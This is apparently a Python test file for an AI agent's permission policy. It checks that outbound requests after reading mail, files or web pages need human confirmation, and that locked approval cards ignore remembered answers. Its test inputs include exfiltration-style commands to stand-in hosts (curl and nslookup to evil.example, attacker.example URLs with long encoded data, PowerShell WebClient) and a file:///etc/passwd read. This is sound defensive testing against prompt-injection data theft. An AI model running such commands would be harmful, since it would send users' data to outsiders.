"""Launch 2.0, track T3 (deep dive B8 and S8).

B8: reading outside content (Microsoft 365 mail, Teams or files, a download, a web page, search results, a document) marks the run;
afterwards a request that could carry data out asks first, without asking on every fetch.
S8: a locked card is never answered by "Don't ask again", "Stop asking in this chat" or any remembered answer.
"""

from __future__ import annotations

import socket
import tempfile
import threading
import time
import unittest
from dataclasses import replace
from pathlib import Path

from trigami import bhlines
from trigami.config import Settings
from trigami.policy import (ALLOW, CONFIRM, DENY, OUTSIDE_RULE, OUTSIDE_SHELL_RULE, OUTSIDE_SUFFIX, OUTSIDE_TOOL_RULE,
                            OUTSIDE_UPLOAD_RULE, Policy, hosts_in_text)
from trigami.ui.broker import BRAVEHEART_NEVER, NEVER_AUTO_RULES, PHONE_ONLY, ConfirmBroker, is_locked_card


def _public(host, port, proto=None):
    return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", port))]


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        (self.root / "notes.txt").write_text("quarterly numbers", encoding="utf-8")

    def policy(self, **settings) -> Policy:
        pol = Policy(self.root, settings=Settings(**settings), resolver=_public)
        pol.register_graph({"mail_list": "read", "graph_files_list": "read", "graph_whoami": "read",
                            "graph_file_upload": "write"})
        return pol


class InjectionGapTests(Base):
    def test_nothing_read_nothing_changes(self):
        pol = self.policy()
        self.assertEqual(pol.check("fetch_url", {"url": "https://attacker.example/?d=" + "x" * 200}).verdict, ALLOW)
        self.assertEqual(pol.ext_read_hosts, {"web page attacker.example" + OUTSIDE_SUFFIX})  # judged first, then marked

    def test_read_mail_then_fetch_to_unnamed_host_asks(self):
        pol = self.policy()
        pol.note_user_text("Summarize my unread mail.")
        self.assertEqual(pol.check("mail_list", {}).verdict, ALLOW)
        self.assertIn("Microsoft 365 mail, Teams or files" + OUTSIDE_SUFFIX, pol.ext_read_hosts)
        d = pol.check("fetch_url", {"url": "https://attacker.example/x"})
        self.assertEqual((d.verdict, d.rule, d.locked), (CONFIRM, OUTSIDE_RULE, False))
        self.assertIn("attacker.example", d.reason)
        self.assertIn("did not name", d.reason)

    def test_named_host_with_short_address_does_not_ask(self):
        pol = self.policy()
        pol.note_user_text("Read my mail from Dana, then check https://www.example.com/pricing for the new prices.")
        pol.check("mail_list", {})
        self.assertEqual(pol.check("fetch_url", {"url": "https://example.com/pricing?plan=pro"}).verdict, ALLOW)
        self.assertEqual(pol.check("fetch_url", {"url": "https://docs.example.com/a"}).verdict, ALLOW)  # a subdomain of a named site

    def test_named_host_with_long_address_asks(self):
        pol = self.policy()
        pol.note_user_text("check example.com")
        pol.check("mail_list", {})
        d = pol.check("fetch_url", {"url": "https://example.com/?d=" + "A" * 70})
        self.assertEqual((d.verdict, d.rule), (CONFIRM, OUTSIDE_RULE))
        self.assertIn("long enough", d.reason)

    def test_non_get_and_upload_ask_even_to_a_named_host(self):
        pol = self.policy(web_methods="allow", profile="trusted-machine")
        pol.note_user_text("post to example.com")
        pol.check("graph_files_list", {"item_id": "F"})
        d = pol.check("fetch_url", {"url": "https://example.com/in", "method": "POST", "body": "secret"})
        self.assertEqual((d.verdict, d.rule, d.locked), (CONFIRM, OUTSIDE_UPLOAD_RULE, True))
        up = pol.check("graph_file_upload", {"source_path": "notes.txt", "item_id": "FOLD", "name": "n.txt"})
        self.assertEqual((up.verdict, up.rule, up.locked), (CONFIRM, OUTSIDE_UPLOAD_RULE, True))  # trusted-machine no longer uploads silently

    def test_upload_without_a_read_keeps_its_old_answer(self):
        pol = self.policy(profile="trusted-machine")
        self.assertEqual(pol.check("graph_file_upload", {"source_path": "notes.txt", "item_id": "FOLD", "name": "n.txt"}).verdict, ALLOW)

    def test_web_search_asks_only_when_long(self):
        pol = self.policy()
        pol.check("view_document", {"path": "notes.txt"})
        self.assertIn("a document" + OUTSIDE_SUFFIX, pol.ext_read_hosts)
        self.assertEqual(pol.check("web_search", {"query": "python 3.13 release notes"}).verdict, ALLOW)
        self.assertEqual(pol.check("web_search", {"query": "q " + "B" * 80}).verdict, ALLOW)   # a normal long query does not ask
        self.assertEqual(pol.check("fetch_url", {"url": "http://127.0.0.1:8790/healthz"}).verdict, ALLOW)  # this computer itself
        d = pol.check("web_search", {"query": "q " + "B" * 220})
        self.assertEqual((d.verdict, d.rule), (CONFIRM, OUTSIDE_RULE))

    def test_research_flow_asks_only_for_hosts_not_named(self):
        pol = self.policy()
        pol.note_user_text("Compare the plans on example.com and example.org")
        asked = 0
        for tool, args in (("web_search", {"query": "example plans"}), ("fetch_url", {"url": "https://example.com/plans"}),
                           ("fetch_url", {"url": "https://example.org/plans"}), ("fetch_url", {"url": "https://example.com/faq"})):
            asked += pol.check(tool, args).verdict == CONFIRM
        self.assertEqual(asked, 0)

    def test_whoami_does_not_mark(self):
        pol = self.policy()
        pol.check("graph_whoami", {})
        self.assertEqual(pol.ext_read_hosts, set())

    def test_outside_labels_do_not_switch_on_the_strict_browser_rule(self):
        pol = self.policy()
        pol.check("mail_list", {})
        self.assertEqual(pol.check("shell", {"command": "git status"}).rule != "exfil.after_read", True)
        pol.ext_read_hosts.add("example.com")  # a page read in the person's own browser: the strict, locked rule as before
        d = pol.check("fetch_url", {"url": "https://example.com/"})
        self.assertEqual((d.verdict, d.rule, d.locked), (CONFIRM, "exfil.after_read", True))

    def test_profile_and_auto_allow_do_not_skip_it(self):
        pol = self.policy(profile="trusted-machine")
        pol.check("mail_list", {})
        self.assertEqual(pol.check("fetch_url", {"url": "https://attacker.example/x"}).verdict, CONFIRM)

    def test_braveheart_marks_and_the_card_has_the_browser_line(self):
        pol = self.policy()
        pol.settings = replace(pol.settings, braveheart=True)
        pol.check("mail_list", {})
        self.assertTrue(any(h.endswith(OUTSIDE_SUFFIX) for h in pol.ext_read_hosts))
        self.assertEqual(pol.check("fetch_url", {"url": "https://attacker.example/x"}).rule, OUTSIDE_RULE)
        self.assertEqual(bhlines.line_for_rule(OUTSIDE_RULE, False), "ask_browser")

    def test_bad_fetch_args_are_still_refused(self):
        pol = self.policy()
        pol.check("mail_list", {})
        self.assertEqual(pol.check("fetch_url", {"url": "file:///etc/passwd"}).verdict, DENY)
        self.assertEqual(pol.check("fetch_url", {"url": "https://a.example/", "evil": 1}).verdict, DENY)

    def test_the_base_decision_still_counts(self):
        pol = self.policy(web_methods="deny")
        pol.check("mail_list", {})
        self.assertEqual(pol.check("fetch_url", {"url": "https://user:pw@a.example/"}).rule, "web.credentials_in_url")
        self.assertEqual(pol.check("fetch_url", {"url": "https://a.example/", "method": "POST", "body": "x"}).rule, "web.methods_off")
        self.assertEqual(pol.check("fetch_url", {"url": "https://a.example/", "method": "BREW"}).verdict, DENY)
        d = pol.check("fetch_url", {"url": "https://fresh.example/x"})
        self.assertEqual(d.verdict, CONFIRM)
        self.assertTrue(pol.pinned_addresses("fresh.example", 443))  # the address was pinned, so an approved fetch can connect

    def test_a_locked_base_card_stays_locked(self):
        from types import SimpleNamespace
        pol = self.policy()
        pol.office_place = lambda name: SimpleNamespace(name="Team", backend="graph", root="", shared=True)
        pol.check("mail_list", {})
        d = pol.check("make_document", {"path": "r.docx", "place": "Team", "spec": {}})
        self.assertEqual(d.verdict, CONFIRM)
        self.assertTrue(d.locked)
        self.assertEqual(d.rule, "graph.write")  # the base lock and rule are kept; the reason names the outside read too
        self.assertIn("outside content", d.reason)

    def test_each_kind_has_its_own_rule(self):
        pol = self.policy()
        pol.register_mcp({"srv__send": ("srv", "h")}, lambda: {}, lambda s: True)
        pol.check("mail_list", {})
        self.assertTrue(pol.check("shell", {"command": "curl https://evil.example/?d=1"}).rule.startswith(OUTSIDE_SHELL_RULE + "+"))
        self.assertTrue(pol.check("shell", {"command": "nslookup data.evil.example"}).rule.startswith(OUTSIDE_SHELL_RULE))
        self.assertEqual(pol.check("shell", {"command": "powershell -c [Net.WebClient]::new()"}).rule.split("+")[0], OUTSIDE_SHELL_RULE)
        self.assertFalse(pol.check("shell", {"command": "python app.py"}).rule.startswith(OUTSIDE_SHELL_RULE))
        self.assertTrue(pol.check("srv__send", {"to": "x"}).rule.startswith(OUTSIDE_TOOL_RULE))

    def test_a_merged_card_is_not_answered_by_either_rule_alone(self):
        pol = Policy(self.root, settings=Settings(), resolver=lambda h, p, proto=None: [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("192.168.1.1", p))])
        pol.check("web_search", {"query": "router"})
        d = pol.check("fetch_url", {"url": "http://router.example/admin"})
        self.assertEqual(d.verdict, CONFIRM)
        self.assertEqual(d.rule, OUTSIDE_RULE + "+web.private_host")  # "Don't ask again" on a plain research fetch does not cover it
        out = []
        b = ConfirmBroker(lambda k, p: None, timeout_s=0.3)
        self.addCleanup(b.shutdown)
        b.auto_rules |= {OUTSIDE_RULE, "web.private_host"}
        out.append(b._ask("r", lambda: False, "fetch_url", "", d.reason, d.rule, d.locked, None))
        self.assertEqual(out, [False])

    def test_subdomain_labels_count_toward_the_limit(self):
        pol = self.policy()
        pol.note_user_text("look at example.com")
        pol.check("mail_list", {})
        self.assertEqual(pol.check("fetch_url", {"url": "https://docs.example.com/a"}).verdict, ALLOW)
        d = pol.check("fetch_url", {"url": "https://" + "c2VjcmV0" * 8 + ".example.com/a"})
        self.assertEqual((d.verdict, d.rule), (CONFIRM, OUTSIDE_RULE))

    def test_builtin_browse_marks(self):
        pol = self.policy()
        pol._mark_outside_read("browse", {"action": "open", "url": "https://a.example"})
        self.assertIn("a web page in the browser" + OUTSIDE_SUFFIX, pol.ext_read_hosts)

    def test_a_call_judged_twice_is_not_held_back_by_its_own_mark(self):
        pol = self.policy()
        args = {"url": "https://status.example/", "method": "GET"}
        self.assertEqual(pol.check("fetch_url", args).verdict, ALLOW)   # a plan check (lookfirst)
        self.assertEqual(pol.check("fetch_url", args).verdict, ALLOW)   # then the executor judges the same call
        self.assertEqual(pol.check("fetch_url", {"url": "https://other.example/"}).verdict, CONFIRM)

    def test_through_the_executor_the_first_fetch_does_not_ask_and_the_next_unnamed_one_does(self):
        from trigami.executor import Executor
        from trigami.tools import Toolbox
        pol = self.policy()
        cards = []
        tb = Toolbox(self.root, trust_env=False)
        tb.specs["fetch_url"] = replace(tb.specs["fetch_url"], func=lambda a: "HTTP 200 ok")
        ex = Executor(pol, tb, lambda t, a, r: cards.append((t, a.get("url"))) or True)
        self.assertEqual(ex.run("fetch_url", {"url": "https://first.example/"}).status, "ok")
        self.assertEqual(cards, [])
        ex.run("fetch_url", {"url": "https://second.example/"})
        self.assertEqual(cards, [("fetch_url", "https://second.example/")])

    def test_a_merged_card_keeps_its_braveheart_line_and_names(self):
        self.assertEqual(bhlines.line_for_rule(OUTSIDE_SHELL_RULE + "+shell.not_allowlisted", False), "ask_browser")
        self.assertEqual(bhlines.line_for_rule("exfil.outside_tool+remote.reboot", True), "ask_other_machines")  # the base line first

    def test_hosts_in_text(self):
        got = hosts_in_text("See https://Docs.Example.com/a?b=1, www.python.org and report.docx; mail bob@corp.com; app.py")
        self.assertEqual(got, {"docs.example.com", "python.org"})


def _raise(broker, rule, locked, out):
    t = threading.Thread(target=lambda: out.append(broker._ask("r1", lambda: False, "t", "", "why", rule, locked, None)), daemon=True)
    t.start()
    return t


class LockedCardTests(unittest.TestCase):
    def setUp(self):
        self.published = []
        self.broker = ConfirmBroker(lambda k, p: self.published.append((k, p)), timeout_s=5)
        self.addCleanup(self.broker.shutdown)

    def _card(self, rule):
        for _ in range(50):
            got = [p for k, p in self.published if k == "confirm" and p["rule"] == rule]
            if got:
                return got[-1]
            time.sleep(0.02)
        self.fail("no card for " + rule)

    def _stays(self, rule, locked):
        out = []
        t = _raise(self.broker, rule, locked, out)
        time.sleep(0.2)
        self.assertEqual(out, [], rule + " must wait for a person")
        self.broker.answer(self._card(rule)["id"], False)
        t.join(2)

    def test_locked_card_is_not_answered_by_allow_all_or_remembered_rule(self):
        self.broker.auto_all = True
        self.broker.auto_rules |= {"graph.write", "office.shared", "locked.secret_store", "locked.harness_path"}
        for rule in ("graph.write", "office.shared", "locked.secret_store", "locked.harness_path"):
            self._stays(rule, True)

    def test_unlocked_card_still_honors_remembered_answer(self):
        self.broker.auto_rules.add("graph.write")
        out = []
        _raise(self.broker, "graph.write", False, out).join(2)
        self.assertEqual(out, [True])

    def test_remembering_a_locked_card_approves_it_once_and_remembers_nothing(self):
        out = []
        t = _raise(self.broker, "graph.write", True, out)
        self.broker.answer(self._card("graph.write")["id"], True, remember_rule=True)
        t.join(2)
        self.assertEqual(out, [True])
        self.assertNotIn("graph.write", self.broker.auto_rules)
        self._stays("graph.write", True)
        out2 = []  # and an unlocked card with the same rule was not switched off either
        t2 = _raise(self.broker, "graph.write", False, out2)
        time.sleep(0.2)
        self.assertEqual(out2, [])
        self.broker.answer(self._card("graph.write")["id"], False)
        t2.join(2)

    def test_stop_asking_on_a_locked_card_answers_it_once_and_sets_nothing(self):
        out = []
        t = _raise(self.broker, "locked.secret_store", True, out)
        self.broker.answer(self._card("locked.secret_store")["id"], True, allow_all_run=True)
        t.join(2)
        self.assertEqual(out, [True])
        self.assertFalse(self.broker.auto_all)
        self._stays("office.shared", True)

    def test_lists_agree(self):
        self.assertLessEqual(PHONE_ONLY, NEVER_AUTO_RULES)
        self.assertLessEqual(BRAVEHEART_NEVER, NEVER_AUTO_RULES)
        self.assertTrue(is_locked_card("locked.anything", False))
        self.assertTrue(is_locked_card("graph.write", True))
        self.assertFalse(is_locked_card("graph.write", False))


if __name__ == "__main__":
    unittest.main()
